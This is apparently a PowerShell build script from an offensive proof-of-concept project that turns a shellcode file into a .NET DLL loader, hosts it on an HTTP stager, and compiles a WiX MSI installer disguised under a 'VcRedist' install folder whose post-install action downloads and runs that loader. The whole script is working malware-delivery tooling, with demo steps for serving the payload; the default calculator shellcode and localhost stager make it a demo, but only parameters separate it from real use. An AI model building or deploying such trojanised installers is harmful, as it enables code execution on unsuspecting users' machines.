param(
    [string]$Shellcode,
    [ValidateSet("auto","x64","x86")]
    [string]$Arch = "auto",
    [string]$InstallDir = '[%LOCALAPPDATA]\VcRedist',
    [string]$StagerHost = "127.0.0.1",
    [int]$StagerPort = 8000
)

$ErrorActionPreference = "Stop"

# Auto-detect arch from shellcode filename
if ($Arch -eq "auto") {
    if ($Shellcode -and (Split-Path $Shellcode -Leaf) -match '86') { $Arch = "x86" }
    else { $Arch = "x64" }
}
$baseDir = Split-Path -Parent (Split-Path -Parent (Split-Path -Parent $PSScriptRoot))
$pocDir = $PSScriptRoot

# Resolve shellcode path
if (-not $Shellcode) {
    if ($Arch -eq "x64") { $Shellcode = Join-Path $baseDir "shellcode\calc64.bin" }
    else { $Shellcode = Join-Path $baseDir "shellcode\calc86.bin" }
}

if (-not [System.IO.Path]::IsPathRooted($Shellcode)) {
    $candidates = @(
        (Join-Path $baseDir $Shellcode),
        (Join-Path $pocDir $Shellcode)
    )
    $resolved = $candidates | Where-Object { Test-Path $_ } | Select-Object -First 1
    if ($resolved) { $Shellcode = $resolved }
}

if (-not (Test-Path $Shellcode)) {
    Write-Error "Shellcode file not found: $Shellcode"
    exit 1
}

Write-Host "`n[+] Shellcode    : $Shellcode" -ForegroundColor Cyan
Write-Host "[+] Arch         : $Arch" -ForegroundColor Cyan
Write-Host "[+] InstallDir   : $InstallDir" -ForegroundColor Cyan
Write-Host "[+] Stager URL   : http://${StagerHost}:${StagerPort}/loader.dll" -ForegroundColor Cyan

$loader  = Join-Path $baseDir "loader\generateLoader.py"
$candle  = Join-Path $baseDir "tools\wix\candle.exe"
$light   = Join-Path $baseDir "tools\wix\light.exe"
$python  = "uv"

$buildDir = Join-Path $pocDir "build"
if (-not (Test-Path $buildDir)) { New-Item -ItemType Directory -Path $buildDir | Out-Null }

$wxsSrc   = Join-Path $pocDir "src\poc-3-post-actions.wxs"
$wxsBuild = Join-Path $buildDir "poc-3-post-actions.wxs"
$msiOut   = Join-Path $buildDir "poc-3-post-actions.msi"
$wwwDir   = Join-Path $pocDir "www"
$wwwDll   = Join-Path $wwwDir "loader.dll"

# Step 1: Build .NET DLL shellcode loader for HTTP hosting
Write-Host "`n[+] Step 1: Building .NET DLL shellcode loader..." -ForegroundColor Green
if (-not (Test-Path $wwwDir)) { New-Item -ItemType Directory -Path $wwwDir | Out-Null }
& $python run --project (Split-Path $loader) $loader $Shellcode -o $wwwDll -c $Arch -dv v4 -t createthread

# Step 2: Prepare WXS with stager URL and fresh GUIDs
Write-Host "`n[+] Step 2: Preparing WXS with stager URL and fresh GUIDs..." -ForegroundColor Green
$guid = [guid]::NewGuid().ToString().ToUpper()
$componentGuid = [guid]::NewGuid().ToString().ToUpper()
$wxsContent = Get-Content $wxsSrc -Raw
$wxsContent = $wxsContent -replace "AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE", $guid
$wxsContent = $wxsContent -replace "CHANGEME_4", $componentGuid
$wxsContent = $wxsContent.Replace('[%LOCALAPPDATA]\VcRedist', $InstallDir)
$wxsContent = $wxsContent.Replace("%%STAGER_HOST%%", $StagerHost)
$wxsContent = $wxsContent.Replace("%%STAGER_PORT%%", $StagerPort.ToString())
Set-Content -Path $wxsBuild -Value $wxsContent -Encoding UTF8

# Step 3: Compile
Write-Host "`n[+] Step 3: Compiling .wxs into .wixobj..." -ForegroundColor Green
& $candle $wxsBuild -arch $Arch -out "$buildDir\"
$wixobj = $wxsBuild -replace "\.wxs$", ".wixobj"

# Step 4: Link
Write-Host "`n[+] Step 4: Linking .wixobj into .msi..." -ForegroundColor Green
& $light -ext WixUIExtension -cultures:en-us -dcl:high -out $msiOut $wixobj

Remove-Item "$buildDir\*.wixpdb" -Force -ErrorAction SilentlyContinue
Remove-Item "$buildDir\*.wixobj" -Force -ErrorAction SilentlyContinue

Write-Host "`n[+] Done: $msiOut" -ForegroundColor Green
Write-Host ""
Write-Host "[*] DEMO STEPS:" -ForegroundColor Yellow
Write-Host "    1. Start web server:  cd $wwwDir && uv run --no-project -m http.server $StagerPort" -ForegroundColor Yellow
Write-Host "    2. Install MSI:       run.bat" -ForegroundColor Yellow
Write-Host "    3. Cleanup:           cleanup.bat" -ForegroundColor Yellow
